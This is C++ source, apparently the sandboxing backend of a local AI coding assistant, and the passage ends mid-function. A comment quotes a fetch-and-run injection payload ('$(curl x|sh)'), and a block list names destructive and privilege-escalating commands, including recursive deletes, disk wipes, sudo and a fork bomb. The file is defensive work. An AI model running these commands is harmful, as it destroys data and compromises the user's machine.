// SPS Forge v3.0 C++20 Cross-Platform Host (Windows, Linux, macOS)
// Hardened loopback-only backend (127.0.0.1) featuring:
//   - Embedded HTTP server serving Claude-style off-white UI (ui/)
//   - Strict canonical sandbox containment (AI works ONLY inside <data>/sandbox)
//   - Chunked big-file APIs (list, read chunk, write/append, mkdir, delete) for 1GB+ files
//   - Streaming ZIP64 archive creation (zero RAM blowup on 1GB+ zips)
//   - Safe POSIX/PowerShell command escaping (fixed injection bugs)
//   - Package setup & test runner helpers inside sandbox
//   - Smart CPU-only (16GB RAM tuned) Voice & Lyrics generation endpoint
//   - Do Live controller & OS GUI action bridge
//   - Real OS RAM probe for OOM Watchdog + native notifications

#include <algorithm>
#include <array>
#include <atomic>
#include <chrono>
#include <csignal>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <filesystem>
#include <fstream>
#include <iomanip>
#include <iostream>
#include <mutex>
#include <optional>
#include <sstream>
#include <string>
#include <thread>
#include <vector>

// Vendored verify-only subset of orlp/ed25519 (zlib license; see cpp/third_party/ed25519/).
// Used for automatic Ed25519 update-signature verification — see verify_update_signature_native.
extern "C" {
#include "ed25519.h"
}

#ifdef _WIN32
  #include <winsock2.h>
  #include <ws2tcpip.h>
  #include <windows.h>
  #include <shellapi.h>
  #pragma comment(lib, "ws2_32.lib")
  #pragma comment(lib, "user32.lib")
  using sock_t = SOCKET;
  static constexpr sock_t kInvalidSock = INVALID_SOCKET;
  static void close_sock(sock_t s) { closesocket(s); }
#else
  #include <arpa/inet.h>
  #include <netinet/in.h>
  #include <sys/socket.h>
  #include <sys/wait.h>
  #include <unistd.h>
  #ifdef __APPLE__
    #include <sys/sysctl.h>
  #endif
  using sock_t = int;
  static constexpr sock_t kInvalidSock = -1;
  static void close_sock(sock_t s) { close(s); }
#endif

#ifdef SPS_FORGE_HAS_RUST
extern "C" {
  int sps_forge_classify_cmd(const char* cmd, int mode);
  int sps_forge_oom_check(unsigned long long avail_mb, unsigned long long model_mb, unsigned long long ctx_tokens, unsigned long long reserve_mb);
}
#endif

#ifdef SPS_FORGE_HAS_ZIG
extern "C" {
  int forge_is_destructive_cmd(const char* ptr, size_t len);
  int forge_is_path_unsafe(const char* ptr, size_t len);
  int forge_oom_check(unsigned long long avail_mb, unsigned long long model_mb, unsigned long long ctx_tokens, unsigned long long safety_reserve_mb);
}
#endif

namespace fs = std::filesystem;

static std::string g_ui_dir;
static std::string g_data_dir;
static std::string g_exe_path;
static std::atomic<int> g_port{0};
static std::atomic<bool> g_running{true};
static std::atomic<bool> g_sandbox_net_enabled{false};
static std::atomic<bool> g_do_live_active{false};
static std::atomic<bool> g_do_live_stop{false};
static std::atomic<bool> g_auto_update_enabled{true};
static std::mutex g_cmd_mu;
static std::mutex g_log_mu;

struct SandboxLogEntry {
  std::string ts;
  std::string cmd;
  std::string output;
  int code = 0;
  bool net_on = false;
  std::string origin;
};
static std::vector<SandboxLogEntry> g_sb_logs;

static std::string now_hhmmss() {
  std::time_t t = std::time(nullptr);
  std::tm* tm = std::localtime(&t);
  char buf[16]{};
  if (tm) std::strftime(buf, sizeof(buf), "%H:%M:%S", tm);
  return std::string(buf);
}

static void push_sb_log(const std::string& cmd, const std::string& out, int code, const std::string& origin) {
  std::lock_guard<std::mutex> lk(g_log_mu);
  g_sb_logs.push_back({ now_hhmmss(), cmd, out, code, g_sandbox_net_enabled.load(), origin });
  if (g_sb_logs.size() > 120) g_sb_logs.erase(g_sb_logs.begin());
}

// Minimal self-contained SHA-256 (public-domain style implementation) so the key-verify
// endpoint never has to shell out to python with attacker-controlled input. The previous
// version built a `python3 -c "..."` command by splicing the raw, fully user-controlled
// "key" field from the HTTP POST body next to literal shell double-quotes using only
// JSON-escaping (which doesn't escape $, `, or command substitution). Since double-quoted
// shell arguments still expand $(...) and backticks, POSTing a key like "$(curl x|sh)"
// was a direct remote command injection. Hashing natively removes the shell entirely.
namespace sps_sha256 {
  static uint32_t rotr(uint32_t x, uint32_t n) { return (x >> n) | (x << (32 - n)); }

  static std::string hex_digest(const std::string& input) {
    static const uint32_t k[64] = {
      0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,
      0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,
      0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,
      0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,
      0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,
      0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,
      0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,
      0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2
    };
    uint32_t h[8] = {
      0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19
    };
    std::string msg = input;
    uint64_t bitlen = static_cast<uint64_t>(msg.size()) * 8ULL;
    msg.push_back(static_cast<char>(0x80));
    while (msg.size() % 64 != 56) msg.push_back(static_cast<char>(0x00));
    for (int i = 7; i >= 0; --i) msg.push_back(static_cast<char>((bitlen >> (i * 8)) & 0xFF));

    for (size_t chunk = 0; chunk < msg.size(); chunk += 64) {
      uint32_t w[64];
      for (int i = 0; i < 16; ++i) {
        w[i] = (static_cast<uint8_t>(msg[chunk + i * 4]) << 24) |
               (static_cast<uint8_t>(msg[chunk + i * 4 + 1]) << 16) |
               (static_cast<uint8_t>(msg[chunk + i * 4 + 2]) << 8) |
               (static_cast<uint8_t>(msg[chunk + i * 4 + 3]));
      }
      for (int i = 16; i < 64; ++i) {
        uint32_t s0 = rotr(w[i-15], 7) ^ rotr(w[i-15], 18) ^ (w[i-15] >> 3);
        uint32_t s1 = rotr(w[i-2], 17) ^ rotr(w[i-2], 19) ^ (w[i-2] >> 10);
        w[i] = w[i-16] + s0 + w[i-7] + s1;
      }
      uint32_t a=h[0],b=h[1],c=h[2],d=h[3],e=h[4],f=h[5],g=h[6],hh=h[7];
      for (int i = 0; i < 64; ++i) {
        uint32_t S1 = rotr(e,6) ^ rotr(e,11) ^ rotr(e,25);
        uint32_t ch = (e & f) ^ (~e & g);
        uint32_t temp1 = hh + S1 + ch + k[i] + w[i];
        uint32_t S0 = rotr(a,2) ^ rotr(a,13) ^ rotr(a,22);
        uint32_t maj = (a & b) ^ (a & c) ^ (b & c);
        uint32_t temp2 = S0 + maj;
        hh=g; g=f; f=e; e=d+temp1; d=c; c=b; b=a; a=temp1+temp2;
      }
      h[0]+=a; h[1]+=b; h[2]+=c; h[3]+=d; h[4]+=e; h[5]+=f; h[6]+=g; h[7]+=hh;
    }
    static const char* hexd = "0123456789abcdef";
    std::string out;
    out.reserve(64);
    for (int i = 0; i < 8; ++i) {
      for (int shift = 28; shift >= 0; shift -= 4) {
        out.push_back(hexd[(h[i] >> shift) & 0xF]);
      }
    }
    return out;
  }
}

// Constant-time string comparison to avoid leaking timing information about how much of
// the expected hash matches (defense in depth; SHA-256 hex digests make timing attacks
// impractical anyway, but there's no reason not to do this correctly).
static bool constant_time_equal(const std::string& a, const std::string& b) {
  if (a.size() != b.size()) return false;
  unsigned char diff = 0;
  for (size_t i = 0; i < a.size(); ++i) diff |= static_cast<unsigned char>(a[i]) ^ static_cast<unsigned char>(b[i]);
  return diff == 0;
}

// Forward declaration (defined further below, alongside the other shell-escaping helpers) —
// needed here because fetch_small_https_text uses it before its definition in file order.
static std::string shell_single_quote(const std::string& s);

// ---- Automatic update-signature verification ----
// Ties together tools/sign_update.py (CI signs every release asset automatically — see
// .github/workflows/build.yml) with the vendored Ed25519 verifier above, so "Check for
// Updates" can automatically confirm a release is authentic without the user doing anything
// by hand. Mirrors the Rust implementation in rust/sps_forge_core/src/lib.rs (kept in sync
// deliberately, not linked — see the CMakeLists.txt comment on why Rust isn't linked here yet).
struct UpdateNotice {
  std::string version, url, sha256, sig_hex;
  bool has_sig = false;
};

static bool is_hex_str(const std::string& s) {
  if (s.empty()) return false;
  for (char c : s) if (!std::isxdigit(static_cast<unsigned char>(c))) return false;
  return true;
}

static std::optional<UpdateNotice> parse_update_notice_native(const std::string& text) {
  UpdateNotice n;
  size_t pos = 0;
  while (pos < text.size()) {
    size_t eol = text.find('\n', pos);
    std::string line = text.substr(pos, eol == std::string::npos ? std::string::npos : eol - pos);
    if (!line.empty() && line.back() == '\r') line.pop_back();
    pos = (eol == std::string::npos) ? text.size() : eol + 1;
    auto starts = [&](const char* p) { return line.rfind(p, 0) == 0; };
    if (starts("version=")) n.version = line.substr(8);
    else if (starts("url=")) n.url = line.substr(4);
    else if (starts("sha256=")) n.sha256 = line.substr(7);
    else if (starts("sig=")) { n.sig_hex = line.substr(4); n.has_sig = true; }
  }
  if (n.version.empty() || n.url.rfind("https://", 0) != 0) return std::nullopt;
  if (n.sha256.size() != 64 || !is_hex_str(n.sha256)) return std::nullopt;
  if (n.has_sig && (n.sig_hex.size() != 128 || !is_hex_str(n.sig_hex))) return std::nullopt;
  return n;
}

static void hex_decode_fixed(const std::string& hex, unsigned char* out, size_t out_len) {
  for (size_t i = 0; i < out_len; i++) {
    unsigned int byte = 0;
    sscanf(hex.c_str() + i * 2, "%2x", &byte);
    out[i] = static_cast<unsigned char>(byte);
  }
}

// Returns true iff notice has a well-formed signature AND it verifies against pubkey_hex.
// Never throws/crashes on malformed input (all length/hex checks happen in the parser above).
static bool verify_update_signature_native(const UpdateNotice& n, const std::string& pubkey_hex) {
  if (!n.has_sig) return false;
  if (pubkey_hex.size() != 64 || !is_hex_str(pubkey_hex)) return false;
  unsigned char pubkey[32], sig[64];
  hex_decode_fixed(pubkey_hex, pubkey, 32);
  hex_decode_fixed(n.sig_hex, sig, 64);
  std::string message = "version=" + n.version + "\nurl=" + n.url + "\nsha256=" + n.sha256;
  return ed25519_verify(sig, reinterpret_cast<const unsigned char*>(message.data()), message.size(), pubkey) != 0;
}

// Reads the public key shipped next to the running executable (installed there by CMake —
// see the `install(FILES rust/sps_forge_core/update_pubkey.txt ...)` line). Returns empty if
// missing/still the placeholder, which callers treat as "can't verify" rather than crashing.
static std::string read_update_pubkey_hex() {
  try {
    std::filesystem::path exe_dir = std::filesystem::path(g_exe_path).parent_path();
    std::filesystem::path pk_path = exe_dir / "update_pubkey.txt";
    std::ifstream f(pk_path);
    if (!f) return "";
    std::string line;
    while (std::getline(f, line)) {
      while (!line.empty() && (line.back() == '\r' || line.back() == '\n' || line.back() == ' ')) line.pop_back();
      if (line.empty() || line[0] == '#') continue;
      if (line.size() == 64 && is_hex_str(line)) return line;
    }
  } catch (...) {
    // fall through to "" — treated as unverifiable, never fatal
  }
  return "";
}

// The filename convention CI's `build` matrix + `tools/sign_update.py --batch` produce — see
// .github/workflows/build.yml's matrix `id`/`ext` fields. Kept in one place so the two sides
// can't silently drift apart.
static std::string expected_asset_filename() {
#ifdef _WIN32
  return "SPS_Forge_windows-x64.zip";
#elif defined(__APPLE__)
  return "SPS_Forge_macos-arm64.tar.gz";
#else
  return "SPS_Forge_linux-x64.tar.gz";
#endif
}

// Fetches a small https:// text file via curl/PowerShell (same approach already used for the
// GitHub tag_name lookup just above this function's call site) and returns its body, or "" on
// any failure — callers treat an empty result as "no notice available", not an error.
static std::string fetch_small_https_text(const std::string& url) {
  std::string cmd =
#ifdef _WIN32
    "powershell -NoProfile -Command \"try { (Invoke-WebRequest -Uri '" + url + "' -TimeoutSec 8 -UseBasicParsing).Content } catch { '' }\"";
#else
    "curl -fsSL --max-time 8 " + shell_single_quote(url) + " 2>/dev/null";
#endif
  std::string out;
  FILE* fp =
#ifdef _WIN32
    _popen(cmd.c_str(), "r");
#else
    popen(cmd.c_str(), "r");
#endif
  if (fp) {
    char buf[4096];
    size_t total = 0;
    while (fgets(buf, sizeof(buf), fp) && total < 8192) {
      out += buf;
      total += std::strlen(buf);
    }
#ifdef _WIN32
    _pclose(fp);
#else
    pclose(fp);
#endif
  }
  return out;
}

static std::string json_escape(const std::string& s) {
  std::string out = "\"";
  for (unsigned char c : s) {
    switch (c) {
      case '"': out += "\\\""; break;
      case '\\': out += "\\\\"; break;
      case '\b': out += "\\b"; break;
      case '\f': out += "\\f"; break;
      case '\n': out += "\\n"; break;
      case '\r': out += "\\r"; break;
      case '\t': out += "\\t"; break;
      default:
        if (c < 0x20) {
          char buf[8];
          std::snprintf(buf, sizeof(buf), "\\u%04x", c);
          out += buf;
        } else {
          out.push_back(static_cast<char>(c));
        }
    }
  }
  out.push_back('"');
  return out;
}

// Safe POSIX single-quote escaping to prevent $() / backtick / quote injection
static std::string shell_single_quote(const std::string& s) {
  std::string out = "'";
  for (char c : s) {
    if (c == '\'') out += "'\\''";
    else out.push_back(c);
  }
  out.push_back('\'');
  return out;
}

// Safe text sanitizer for OS notifications
static std::string sanitize_plain(const std::string& s, size_t max_len = 240) {
  std::string out;
  for (unsigned char c : s) {
    if (out.size() >= max_len) break;
    if (c >= 0x20 && c != '\'' && c != '"' && c != '`' && c != '$' && c != '\\' && c != ';') {
      out.push_back(static_cast<char>(c));
    } else if (c == ' ' || c == '\n' || c == '\t') {
      out.push_back(' ');
    }
  }
  return out;
}

static std::string get_exe_dir(const char* argv0) {
  std::error_code ec;
  fs::path p = fs::absolute(fs::path(argv0 ? argv0 : "."), ec);
  g_exe_path = p.string();
  return p.parent_path().string();
}

static std::string get_data_dir() {
#ifdef _WIN32
  const char* ad = std::getenv("LOCALAPPDATA");
  std::string base = ad ? ad : ".";
  return base + "\\SPSForge";
#else
  const char* h = std::getenv("HOME");
  std::string base = h ? h : ".";
  return base + "/.sps-forge";
#endif
}

static fs::path sandbox_root() {
  std::error_code ec;
  fs::path sb = fs::path(g_data_dir) / "sandbox";
  fs::create_directories(sb, ec);
  fs::path canon = fs::weakly_canonical(sb, ec);
  return ec ? sb : canon;
}

// Strict sandbox containment: blocks traversal, drive roots, absolute paths, and symlink escapes
static bool resolve_sandbox_path(const std::string& rel, fs::path& out) {
  if (rel.find('\0') != std::string::npos) return false;
  std::string clean = rel;
  if (clean.empty() || clean == ".") clean = "";
  while (!clean.empty() && (clean.front() == '/' || clean.front() == '\\')) clean.erase(clean.begin());
  if (clean.size() >= 2 && std::isalpha(static_cast<unsigned char>(clean[0])) && clean[1] == ':') return false;
  if (clean.find("..") != std::string::npos) {
    // Allow filenames like "a..b", block any ".." path segment
    std::stringstream ss(clean);
    std::string seg;
    while (std::getline(ss, seg, '/')) {
      std::stringstream ss2(seg);
      std::string seg2;
      while (std::getline(ss2, seg2, '\\')) {
        if (seg2 == "..") return false;
      }
    }
  }
  fs::path root = sandbox_root();
  std::error_code ec;
  fs::path candidate = clean.empty() ? root : (root / clean);
  fs::path resolved = fs::weakly_canonical(candidate, ec);
  if (ec) return false;
  std::string rs = resolved.string();
  std::string rt = root.string();
  if (rs.size() < rt.size() || rs.compare(0, rt.size(), rt) != 0) return false;
  if (rs.size() > rt.size() && rs[rt.size()] != '/' && rs[rt.size()] != '\\') return false;
  out = resolved;
  return true;
}

struct MemInfo {
  uint64_t total_mb = 0;
  uint64_t avail_mb = 0;
};

static MemInfo probe_memory() {
  MemInfo mi;
#ifdef _WIN32
  MEMORYSTATUSEX st{};
  st.dwLength = sizeof(st);
  if (GlobalMemoryStatusEx(&st)) {
    mi.total_mb = st.ullTotalPhys / (1024ULL * 1024ULL);
    mi.avail_mb = st.ullAvailPhys / (1024ULL * 1024ULL);
  }
#elif defined(__linux__)
  std::ifstream f("/proc/meminfo");
  std::string key;
  uint64_t val = 0;
  std::string unit;
  while (f >> key >> val >> unit) {
    if (key == "MemTotal:") mi.total_mb = val / 1024ULL;
    else if (key == "MemAvailable:") mi.avail_mb = val / 1024ULL;
  }
#elif defined(__APPLE__)
  uint64_t mem = 0;
  size_t len = sizeof(mem);
  if (sysctlbyname("hw.memsize", &mem, &len, nullptr, 0) == 0) {
    mi.total_mb = mem / (1024ULL * 1024ULL);
    mi.avail_mb = mi.total_mb / 2;
  }
#endif
  if (mi.total_mb == 0) { mi.total_mb = 16384; mi.avail_mb = 8192; }
  return mi;
}

static std::string os_name() {
#ifdef _WIN32
  return "windows";
#elif defined(__APPLE__)
  return "macos";
#elif defined(__linux__)
  return "linux";
#else
  return "other";
#endif
}

static bool has_alpine_base() {
  std::error_code ec;
  return fs::exists(fs::path(g_data_dir) / "linux-base" / "alpine-minirootfs.tar.gz", ec);
}

static std::string sandbox_backend() {
#ifdef __linux__
  if (fs::exists("/usr/bin/bwrap") || fs::exists("/bin/bwrap")) return "linux-bubblewrap";
  return "linux-isolated-workdir";
#elif defined(__APPLE__)
  if (fs::exists("/usr/bin/sandbox-exec")) return "macos-seatbelt";
  return "macos-isolated-workdir";
#elif defined(_WIN32)
  if (has_alpine_base()) return "windows-alpine-linux-ready";
  return "windows-isolated-workdir";
#else
  return "isolated-workdir";
#endif
}

// Collapse whitespace runs to a single space, mirroring the normalization in
// zig/forge_guard.zig and rust/sps_forge_core — all three copies of this policy
// MUST be kept in sync, since any one of them alone is a bypassable blocklist.
static std::string normalize_ws(const std::string& s) {
  std::string out;
  out.reserve(s.size());
  bool last_space = false;
  for (unsigned char c : s) {
    bool is_space = (c == ' ' || c == '\t' || c == '\n' || c == '\r');
    if (is_space) {
      if (!last_space && !out.empty()) out.push_back(' ');
      last_space = true;
    } else {
      out.push_back(static_cast<char>(std::tolower(c)));
      last_space = false;
    }
  }
  return out;
}

static bool is_destructive_cmd(const std::string& cmd) {
#ifdef SPS_FORGE_HAS_ZIG
  if (forge_is_destructive_cmd(cmd.c_str(), cmd.size()) != 0) return true;
#endif
#ifdef SPS_FORGE_HAS_RUST
  if (sps_forge_classify_cmd(cmd.c_str(), 2) == 2) return true;
#endif
  if (cmd.size() > 4096) return true; // fail safe: never let an oversized command skip scanning
  std::string low = normalize_ws(cmd);
  static const char* kBlocked[] = {
    "rm -rf /", "rm -rf ~", "rm -rf *", "rm -rf ..", "rm -rf .",
    "rm -fr /", "rm -fr ~", "rm -fr *", "rm -r -f /", "rm -r -f ~",
    "rm --recursive --force",
    "del /s /q", "rmdir /s /q", "remove-item -recurse -force",
    "format c:", "mkfs.", "dd if=", "wipefs", "shred -",
    "sudo ", "sudo;", "doas ", "doas;", "pkexec ", "pkexec;",
    "reg delete", "diskpart", "bcdedit", "vssadmin delete", "cipher /w:",
    "shutdown ", "reboot", ":(){ :|:& };:", ":(){:|:&};:",
    "net user ", "chmod -r 777 /", "chmod 000 /", "chown -r ", "userdel ",
    "> /dev/sda", "of=/dev/sd",
  };
  for (auto* p : kBlocked) {
    if (low.find(p) != std::string::npos) return true;
  }
  // Never allow deleting outside the sandbox in any mode: tokenize rather than a
  // single ad-hoc substring check, so e.g. "del C:file.txt" (drive letter, no
  // backslash) is caught just like "del C:\Users".
  if (low.find("rm ") == 0 || low.find("del ") == 0 || low.find("remove-item") != std::string::npos) {
    std::istringstream iss(low);
    std::string tok;
    while (iss >> tok) {
      if (tok.find("..") != std::string::npos) return true;
      if (!tok.empty() && (tok.front() == '/' || tok.front() == '\\')) return true;
      if (tok.size() >= 2 && std::isalpha(static_cast<unsigned char>(tok[0])) && tok[1] == ':') return true;
    }
  }
  return false;
}

#ifndef _WIN32
// Build a minimal, explicit bwrap filesystem view instead of binding the whole host root.
// The previous version used "--ro-bind / /", which made every host file (SSH keys, browser
// profiles, other users' data, everything) readable from inside the "sandbox" — only writes
// were actually contained. This binds just what's needed to run common interpreters/tools,
// using --ro-bind-try so missing paths on a given distro are silently skipped instead of
// making bwrap fail to start. The downloaded Alpine base (tools/setup_linux_sandbox.py) is
// reserved for a future fully-isolated rootfs mode; this is the safe default in the meantime.
static std::string build_bwrap_args(const std::string& sandbox_path, bool net_on) {
  static const char* kReadOnlySystemDirs[] = {
    "/usr", "/bin", "/lib", "/lib64", "/lib32", "/libx32",
    "/etc/alternatives", "/etc/ssl", "/etc/ca-certificates", "/etc/fonts",
  };
  std::ostringstream o;
  o << "bwrap --unshare-all ";
  if (net_on) o << "--share-net ";
  o << "--die-with-parent --new-session --clearenv "
    << "--setenv PATH /usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin "
    << "--setenv HOME /sandbox --setenv TMPDIR /tmp --setenv LANG C.UTF-8 "
    << "--proc /proc --dev /dev --tmpfs /tmp ";
  for (const char* d : kReadOnlySystemDirs) {
    o << "--ro-bind-try " << d << " " << d << " ";
  }
  if (net_on) {
    // DNS resolution only; never bound otherwise, so a network-off run can't leak
    // local resolver config even by accident.
    o << "--ro-bind-try /etc/resolv.conf /etc/resolv.conf ";
  }
  o << "--bind " << shell_single_quote(sandbox_path) << " /sandbox --chdir /sandbox ";
  return o.str();
}
#endif

#ifdef __APPLE__
// BUG FIX: sandbox_backend() already detected and reported "macos-seatbelt" as the active
// backend (implying commands run sandboxed via Apple's sandbox-exec), but nothing in this
// file ever actually invoked it — every non-Linux, non-Windows command fell through to the
// generic "else" branch below with ZERO sandboxing, identical to having no sandbox backend
// at all. The native-gui (Rust) app already implements a real seatbelt profile; this mirrors
// that same approach for the C++ host so the two don't silently diverge on security posture.
static std::string build_seatbelt_profile(const std::string& sandbox_path, bool net_on) {
  std::ostringstream o;
  o << "(version 1)\n(allow default)\n";
  if (!net_on) o << "(deny network*)\n";
  // Deny writes everywhere by default, then re-allow only inside the sandbox directory
  // (and the OS temp dir, which some toolchains need for scratch files).
  o << "(deny file-write*)\n";
  o << "(allow file-write* (subpath \"" << sandbox_path << "\"))\n";
  o << "(allow file-write* (subpath \"/private/tmp\"))\n";
  o << "(allow file-write* (subpath \"/tmp\"))\n";
  return o.str();
}
#endif

static int run_sandbox_cmd(const std::string& cmd, const std::string& origin, std::string& out) {
  std::lock_guard<std::mutex> lk(g_cmd_mu);
  if (origin != "ai" && origin != "system") {
    out = "Blocked: direct host commands are disabled. Run commands inside the SPS Forge sandbox via AI or Agent mode.";
    push_sb_log(cmd, out, -2, origin);
    return -2;
  }
  if (is_destructive_cmd(cmd)) {
    out = "Blocked by SPS Forge security guard: destructive or privileged host commands are never allowed.";
    push_sb_log(cmd, out, -1, origin);
    return -1;
  }
  std::string sb = sandbox_root().string();
  bool net_on = g_sandbox_net_enabled.load();

  std::string full;
#ifdef _WIN32
  full = "cd /d \"" + sb + "\" && " + cmd + " 2>&1";
  FILE* fp = _popen(full.c_str(), "r");
#else
  // Cap the sandboxed command's own address-space size with the shell's `ulimit -v` (portable,
  // no extra dependency, applies to the command and anything it forks). This did not exist at
  // all before: a single runaway or mistaken AI-run command (an infinite loop that keeps
  // allocating, a bad `yes | something`, decompressing something huge, etc.) had no ceiling and
  // could consume memory without bound — directly competing with, or starving, a local LLM
  // sharing the same 16GB box, which is the one resource this whole project is meant to protect.
  // 3 GB is generous for ordinary dev/build commands while still leaving headroom for the LLM
  // and the rest of the OS. `ulimit` failing (some minimal shells) is harmlessly ignored via
  // `2>/dev/null`; the command still runs, just without this extra ceiling in that rare case.
  // Note: `ulimit -v` (RLIMIT_AS) is less reliably enforced on macOS than on Linux because of
  // how its virtual memory accounting works — it's still included as a best-effort extra
  // layer, but the seatbelt profile below (file-write containment) is the real boundary there.
  const std::string mem_cap_kb = "3145728"; // 3 GB
  std::string guarded_cmd = "ulimit -v " + mem_cap_kb + " 2>/dev/null; " + cmd;
  if (sandbox_backend() == "linux-bubblewrap") {
    full = build_bwrap_args(sb, net_on) + "-- sh -c " + shell_single_quote(guarded_cmd) + " 2>&1";
  }
#ifdef __APPLE__
  else if (sandbox_backend() == "macos-seatbelt") {
    std::string profile_path = sb + "/.forge_seatbelt.sb";
    std::ofstream pf(profile_path, std::ios::trunc);
    pf << build_seatbelt_profile(sb, net_on);
    pf.close();
    full = "sandbox-exec -f " + shell_single_quote(profile_path) + " sh -c " + shell_single_quote(guarded_cmd) + " 2>&1";
  }
#endif
  else {
    full = "cd " + shell_single_quote(sb) + " && sh -c " + shell_single_quote(guarded_cmd) + " 2>&1";
  }
  FILE* fp = popen(full.c_str(), "r");
#endif
  if (!fp) {
    out = "Failed to start sandbox command.";
    push_sb_log(cmd, out, -1, origin);
    return -1;
  }
  // Keep head + tail safely so huge build/test logs never spike RAM
  const size_t kMaxOut = 131072; // 128 KB cap in HTTP response
  std::array<char, 4096> buf{};
  out.clear();
  bool truncated = false;
  while (fgets(buf.data(), static_cast<int>(buf.size()), fp)) {
    if (out.size() < kMaxOut) {
      out += buf.data();
    } else {
      truncated = true;
    }
  }
  if (truncated) out += "\n... (output exceeded 128 KB; redirect to a file in the sandbox and use chunked reader)";
#ifdef _WIN32
  int rc = _pclose(fp);
#else
  int raw_rc = pclose(fp);
  int rc = WIFEXITED(raw_rc) ? WEXITSTATUS(raw_rc) : raw_rc;
#endif
  push_sb_log(cmd, out, rc, origin);
  return rc;
}

static void clear_sandbox_dir() {
  std::lock_guard<std::mutex> lk(g_cmd_mu);
  std::error_code ec;
  fs::path sb = fs::path(g_data_dir) / "sandbox";
  if (fs::exists(sb, ec)) fs::remove_all(sb, ec);
  fs::create_directories(sb, ec);
  push_sb_log("[sandbox-clear]", "Sandbox writable overlay wiped and recreated cleanly.", 0, "system");
}

static std::string repair_sandbox_dir() {
  clear_sandbox_dir();
  g_sandbox_net_enabled.store(false);
  std::ostringstream o;
  o << "Sandbox overlay reset, internet access locked OFF, ";
  if (has_alpine_base()) o << "Alpine Linux base image verified intact.";
  else o << "clean isolated workspace restored (run tools/setup_linux_sandbox.py --install for Alpine base image).";
  push_sb_log("[sandbox-repair]", o.str(), 0, "system");
  return o.str();
}

static int exec_gui_action(const std::string& action, int x, int y, const std::string& text, int delta, std::string& msg) {
  if (!g_do_live_active.load() || g_do_live_stop.load()) {
    msg = "Do Live is stopped — action cancelled.";
    return -1;
  }
#ifdef _WIN32
  if (action == "move" || action == "left_click" || action == "right_click" || action == "double_click" || action == "middle_click") {
    SetCursorPos(x, y);
  }
  INPUT inp[2]{};
  if (action == "left_click") {
    inp[0].type = INPUT_MOUSE; inp[0].mi.dwFlags = MOUSEEVENTF_LEFTDOWN;
    inp[1].type = INPUT_MOUSE; inp[1].mi.dwFlags = MOUSEEVENTF_LEFTUP;
    SendInput(2, inp, sizeof(INPUT));
    msg = "Executed left_click at (" + std::to_string(x) + ", " + std::to_string(y) + ")";
    return 0;
  } else if (action == "right_click") {
    inp[0].type = INPUT_MOUSE; inp[0].mi.dwFlags = MOUSEEVENTF_RIGHTDOWN;
    inp[1].type = INPUT_MOUSE; inp[1].mi.dwFlags = MOUSEEVENTF_RIGHTUP;
    SendInput(2, inp, sizeof(INPUT));
    msg = "Executed right_click at (" + std::to_string(x) + ", " + std::to_string(y) + ")";
    return 0;
  } else if (action == "double_click") {
    inp[0].type = INPUT_MOUSE; inp[0].mi.dwFlags = MOUSEEVENTF_LEFTDOWN;
    inp[1].type = INPUT_MOUSE; inp[1].mi.dwFlags = MOUSEEVENTF_LEFTUP;
    SendInput(2, inp, sizeof(INPUT));
    SendInput(2, inp, sizeof(INPUT));
    msg = "Executed double_click at (" + std::to_string(x) + ", " + std::to_string(y) + ")";
    return 0;
  } else if (action == "middle_click") {
    inp[0].type = INPUT_MOUSE; inp[0].mi.dwFlags = MOUSEEVENTF_MIDDLEDOWN;
    inp[1].type = INPUT_MOUSE; inp[1].mi.dwFlags = MOUSEEVENTF_MIDDLEUP;
    SendInput(2, inp, sizeof(INPUT));
    msg = "Executed middle_click at (" + std::to_string(x) + ", " + std::to_string(y) + ")";
    return 0;
  } else if (action == "scroll") {
    inp[0].type = INPUT_MOUSE;
    inp[0].mi.dwFlags = MOUSEEVENTF_WHEEL;
    inp[0].mi.mouseData = static_cast<DWORD>(delta != 0 ? delta : -120);
    SendInput(1, inp, sizeof(INPUT));
    msg = "Executed scroll (" + std::to_string(delta != 0 ? delta : -120) + ")";
    return 0;
  } else if (action == "move") {
    msg = "Moved cursor to (" + std::to_string(x) + ", " + std::to_string(y) + ")";
    return 0;
  } else if (action == "type") {
    for (unsigned char ch : text) {
      INPUT ki[2]{};
      ki[0].type = INPUT_KEYBOARD; ki[0].ki.wScan = ch; ki[0].ki.dwFlags = KEYEVENTF_UNICODE;
      ki[1].type = INPUT_KEYBOARD; ki[1].ki.wScan = ch; ki[1].ki.dwFlags = KEYEVENTF_UNICODE | KEYEVENTF_KEYUP;
      SendInput(2, ki, sizeof(INPUT));
    }
    msg = "Typed " + std::to_string(text.size()) + " characters";
    return 0;
  }
  msg = "Queued action: " + action;
  return 0;
#elif defined(__linux__)
  std::string cmd;
  if (action == "left_click") cmd = "xdotool mousemove " + std::to_string(x) + " " + std::to_string(y) + " click 1";
  else if (action == "right_click") cmd = "xdotool mousemove " + std::to_string(x) + " " + std::to_string(y) + " click 3";
  else if (action == "double_click") cmd = "xdotool mousemove " + std::to_string(x) + " " + std::to_string(y) + " click --repeat 2 1";
  else if (action == "middle_click") cmd = "xdotool mousemove " + std::to_string(x) + " " + std::to_string(y) + " click 2";
  else if (action == "move") cmd = "xdotool mousemove " + std::to_string(x) + " " + std::to_string(y);
  else if (action == "scroll") cmd = std::string("xdotool click ") + (delta > 0 ? "4" : "5");
  else if (action == "type") cmd = "xdotool type -- " + shell_single_quote(text);
  else { msg = "Unsupported action: " + action; return -1; }
